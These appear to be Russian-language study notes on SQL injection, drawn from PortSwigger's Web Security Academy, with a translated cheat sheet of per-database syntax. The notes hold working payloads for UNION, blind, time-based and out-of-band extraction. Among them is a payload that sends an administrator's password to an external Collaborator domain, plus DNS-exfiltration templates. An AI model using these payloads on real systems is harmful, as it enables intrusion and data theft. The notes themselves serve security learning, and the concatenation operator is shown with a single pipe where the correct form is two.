Источник: https://portswigger.net/web-security/sql-injection

SQL-инъекция (SQLi) — это уязвимость в системе веб-безопасности, которая позволяет злоумышленнику вмешиваться в запросы, которые приложение отправляет в базу данных.
Это может позволить злоумышленнику просматривать данные, которые обычно недоступны. Это могут быть данные, принадлежащие другим пользователям, или любые другие данные, к которым приложение имеет доступ. Во многих случаях злоумышленник может изменять или удалять эти данные, что приводит к постоянным изменениям в содержимом или поведении приложения.


## Как обнаружить уязвимости, связанные с внедрением SQL-кода

Вы можете обнаружить внедрение SQL-кода вручную, проведя систематический набор тестов для каждой точки входа в приложение. Для этого обычно отправляют:
- Символ одинарной кавычки `'` и поиск ошибок или других аномалий.
- Некоторые специфичные для SQL синтаксические конструкции, которые преобразуются в базовое (исходное) значение точки входа и в другое значение, а также поиск систематических различий в ответах приложения.
- Логические условия, такие как `OR 1=1` и `OR 1=2`, и поиск различий в ответах приложения.
- Полезные нагрузки, предназначенные для создания временных задержек при выполнении SQL-запроса, и поиск различий во времени отклика.
- Полезные нагрузки OAST, предназначенные для запуска внеполосного сетевого взаимодействия при выполнении SQL-запроса, а также для отслеживания любых возникающих взаимодействий.


Примеры:

Нормальный запрос - https://insecure-website.com/products?category=Gifts 
(SELECT * FROM products WHERE category = 'Gifts' AND released = 1)
Инъекция - https://insecure-website.com/products?category=Gifts'--
(SELECT * FROM products WHERE category = 'Gifts'--' AND released = 1)

-- - комментарий

Инъекция - https://insecure-website.com/products?category=Gifts'+OR+1=1--
Позволяет вывести все данные, так как значение всегда истина


# Конструкция UNION

Ключевое слово `UNION` позволяет выполнить один или несколько дополнительных `SELECT` запросов и добавить результаты к исходному запросу. Например:

`SELECT a, b FROM table1 UNION SELECT c, d FROM table2`

У UNION есть 2 важных правила:
1)  Количество возвращаемых столбцов должно быть одинаковым у всех SELECT
2)  Тип данных должен быть одинаковым у всех SELECT

Чтобы узнать количество возвращаемых столбцов можно использовать следующие методы 
1) ' ORDER BY 1--    Эта конструкция делает сортировку по первому элементу. Можно увеличивать цифру, пока ответ не выдаст ошибку (' ORDER BY 2-- ', ORDER BY 3--)
2) ' UNION SELECT NULL-- Эта конструкция выведет NULL, что будет не нарушать второе правило и выдаст ошибку, если количество полей не соответствует у разных SELECT

В Oracle есть встроенная таблица dual, которую иногда можно использовать для теста
' UNION SELECT NULL FROM DUAL--

  
  # # - символ комментария тоже


# Содержимое таблиц в БД

SELECT * FROM information_schema.tables - позволяет посмотреть информацию о БД (Кроме Oracle) 
	- TABLE_SCHEMA - Имя базы данных
	- TABLE_NAME - Имя таблицы
	- TABLE_TYPE - Тип таблицы
	- TABLE_ROWS - Количество строк
	- DATA_LENGTH - Размер данных таблицы
	- CREATE_TIME - Дата и время создания таблицы

SELECT * FROM information_schema.columns WHERE table_name = 'Users' - позволяет посмотреть информацию о конкретной таблице

В Oracle
SELECT * FROM all_tables

SELECT * FROM all_tab_columns WHERE table_name = 'USERS'


# Слепая SQLi
При слепой инъекции мы можем ориентироваться на ответы сервера только в булевом формате. Нужно найти отличие поведения при True и False, для этого мы например можем использовать cookie.
`AND '1'='1` - Всегда верно
`AND '1'='2` - Всегда ложь

После этого мы можем внедрять любые конструкции подгоняя их под булеву логику.

Чтобы выяснить существует ли таблица, можем попробовать сделать запрос к ней
`AND (SELECT 'a' FROM users)='a'`
Также можно проверить конкретного пользователя
`AND (SELECT username FROM users WHERE username='administrator') = 'administrator`
Проверка длины пароля посредством LENGTH(password)
Также можно использовать конструкцию SUBSTRING(password,1,1) для подбора каждого символа пароля. Делать это можно при помощи BurpSuite Intruder или скрипта на питоне.


## Использование слепой SQL-инъекции для создания временных задержек

```
'; IF (1=2) WAITFOR DELAY '0:0:10'-- 
'; IF (1=1) WAITFOR DELAY '0:0:10'--
```

Пример использования
```
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```

Либо такой формат
```
|| (SELECT CASE WHEN (1=1) THEN pg_sleep(2) ELSE pg_sleep(0) END)--

' || (SELECT CASE WHEN (username='administrator' and SUBSTRING(password,1,1)='a') THEN pg_sleep(2) ELSE pg_sleep(0) END FROM users)-- 
```

В случае если на сервере настроен асинхронный способ работы, задержки не помогут. Тогда остаётся последний способ, который заключается в создании внеполосного сетевого взаимодействия при помощи Burp Collaborator. Используем такую формулировку:
```
'||+(SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//xz04j6lcpsbu5s099uzs6z7vym4ds5gu.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual)--
```
Открыв collaborator мы увидим, что поступали пинги.

За счет этого можно получить информацию с БД. Например вывод пароля администратора

```
'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.u941t3v9zplrfpa6jr9pgwhs8jea24qt.oastify.com">+%25remote%3b]>'),'/l')+FROM+dual--
```













# Шпаргалка по SQL-инъекциям

Эта шпаргалка по SQL-инъекциям содержит примеры полезного синтаксиса, который можно использовать для выполнения различных задач, часто возникающих при проведении атак с использованием SQL-инъекций.

## Конкатенация строк

Вы можете объединить несколько строк в одну.

|   |   |
|---|---|
|Oracle|`'foo'\|'bar'`|
|Майкрософт|`'foo'+'bar'`|
|PostgreSQL|`'foo'\|'bar'`|
|MySQL|`'foo' 'bar'` [Обратите внимание на пробел между двумя строками]  <br>`CONCAT('foo','bar')`|

## Подстрока

Вы можете извлечь часть строки, начиная с указанного смещения и до указанной длины. Обратите внимание, что индекс смещения начинается с 1. Каждое из следующих выражений вернёт строку `ba`.

|   |   |
|---|---|
|Oracle|`SUBSTR('foobar', 4, 2)`|
|Майкрософт|`SUBSTRING('foobar', 4, 2)`|
|PostgreSQL|`SUBSTRING('foobar', 4, 2)`|
|MySQL|`SUBSTRING('foobar', 4, 2)`|

## Комментарии

С помощью комментариев можно сократить запрос и удалить часть исходного запроса, следующую за введенными данными.

|   |   |
|---|---|
|Oracle|`--comment   `|
|Майкрософт|`--comment   /*comment*/`|
|PostgreSQL|`--comment   /*comment*/`|
|MySQL|`#comment`  <br>`-- comment` [Note the space after the double dash]  <br>`/*comment*/`|

## Database version

You can query the database to determine its type and version. This information is useful when formulating more complicated attacks.

|   |   |
|---|---|
|Oracle|`SELECT banner FROM v$version   SELECT version FROM v$instance   `|
|Майкрософт|`SELECT @@version`|
|PostgreSQL|`SELECT version()`|
|MySQL|`SELECT @@version`|

## Содержимое базы данных

Вы можете просмотреть список таблиц, существующих в базе данных, и столбцов, содержащихся в этих таблицах.

|   |   |
|---|---|
|Oracle|`SELECT * FROM all_tables   SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'`|
|Майкрософт|`SELECT * FROM information_schema.tables   SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'   `|
|PostgreSQL|`SELECT * FROM information_schema.tables   SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'   `|
|MySQL|`SELECT * FROM information_schema.tables   SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'   `|

## Условные ошибки

Вы можете проверить одно логическое условие и вызвать ошибку базы данных, если условие выполняется.

|   |   |
|---|---|
|Oracle|`SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual`|
|Майкрософт|`SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END`|
|PostgreSQL|`1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)`|
|MySQL|`SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')`|

## Извлечение данных с помощью видимых сообщений об ошибках

Вы можете получить сообщения об ошибках, в которых содержатся конфиденциальные данные, возвращённые вашим вредоносным запросом.

|   |   |
|---|---|
|Майкрософт|`SELECT 'foo' WHERE 1 = (SELECT 'secret') > Conversion failed when converting the varchar value 'secret' to data type int.`|
|PostgreSQL|`SELECT CAST((SELECT password FROM users LIMIT 1) AS int) > invalid input syntax for integer: "secret"`|
|MySQL|`SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret'))) > XPATH syntax error: '\secret'`|

## Пакетные (или составные) запросы

Вы можете использовать пакетные запросы для последовательного выполнения нескольких запросов. Обратите внимание, что, хотя последующие запросы выполняются, результаты не возвращаются в приложение. Таким образом, этот метод в основном используется для устранения уязвимостей, связанных с отсутствием контроля, когда второй запрос может вызвать поиск DNS, условную ошибку или задержку по времени.

|   |   |
|---|---|
|Oracle|`Does not support batched queries.`|
|Майкрософт|`QUERY-1-HERE; QUERY-2-HERE   QUERY-1-HERE QUERY-2-HERE`|
|PostgreSQL|`QUERY-1-HERE; QUERY-2-HERE`|
|MySQL|`QUERY-1-HERE; QUERY-2-HERE`|

#### Примечание

В MySQL пакетные запросы обычно нельзя использовать для внедрения SQL-кода. Однако иногда это возможно, если целевое приложение использует определенные API-интерфейсы PHP или Python для взаимодействия с базой данных MySQL.

## Задержки по времени

При обработке запроса в базе данных может возникнуть задержка по времени. В следующем примере возникнет безусловная задержка по времени в 10 секунд.

|   |   |
|---|---|
|Oracle|`dbms_pipe.receive_message(('a'),10)`|
|Майкрософт|`WAITFOR DELAY '0:0:10'`|
|PostgreSQL|`SELECT pg_sleep(10)`|
|MySQL|`SELECT SLEEP(10)`|

## Условные временные задержки

Вы можете проверить одно логическое условие и запустить временную задержку, если условие выполняется.

|   |   |
|---|---|
|Oracle|`SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'\|dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual`|
|Майкрософт|`IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'`|
|PostgreSQL|`SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END`|
|MySQL|`SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')`|

## Поиск DNS

Вы можете заставить базу данных выполнить поиск DNS для внешнего домена. Для этого вам нужно будет использовать [Burp Collaborator](https://portswigger.net/burp/documentation/desktop/tools/collaborator) для создания уникального поддомена Burp Collaborator, который вы будете использовать в своей атаке, а затем опросить сервер Collaborator, чтобы убедиться, что поиск DNS состоялся.

|            |                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             |
| ---------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Oracle     | (XXE) уязвимость, позволяющая инициировать поиск DNS. Уязвимость была устранена, но существует множество неустранённых установок Oracle:<br><br>`SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual`<br><br>Следующий метод работает на полностью устранённых установках Oracle, но требует повышенных привилегий:<br><br>`SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')` |
| Майкрософт | `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'`                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |
| PostgreSQL | `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'`                                                                                                                                                                                                                                                                                                                                                                                                                                                        |
| MySQL      | Следующие методы работают только в Windows:<br><br>`LOAD_FILE('\\\\BURP-COLLABORATOR-SUBDOMAIN\\a')`  <br>`SELECT ... INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'`                                                                                                                                                                                                                                                                                                                                                     |

## Поиск DNS с извлечением данных

Вы можете заставить базу данных выполнить поиск DNS во внешнем домене, содержащем результаты внедренного запроса. Для этого вам нужно будет использовать [Burp Collaborator](https://portswigger.net/burp/documentation/desktop/tools/collaborator) для создания уникального поддомена Burp Collaborator, который вы будете использовать в своей атаке, а затем опрашивать сервер Collaborator, чтобы получать сведения о любых взаимодействиях с DNS, включая извлеченные данные.

|            |                                                                                                                                                                                                                                                                                                              |
| ---------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| Oracle     | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'\|(SELECT YOUR-QUERY-HERE)\|'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual`                                                                                            |
| Майкрософт | `declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')`                                                                                                                                                                               |
| PostgreSQL | `create OR replace function f() returns void as $$   declare c text;   declare p text;   begin   SELECT into p (SELECT YOUR-QUERY-HERE);   c := 'copy (SELECT '''') to program ''nslookup '\|p\|'.BURP-COLLABORATOR-SUBDOMAIN''';   execute c;   END;   $$ language plpgsql security definer;   SELECT f();` |
| MySQL      | Следующий метод работает только в Windows:  <br>`SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\BURP-COLLABORATOR-SUBDOMAIN\a'`                                                                                                                                                                                    |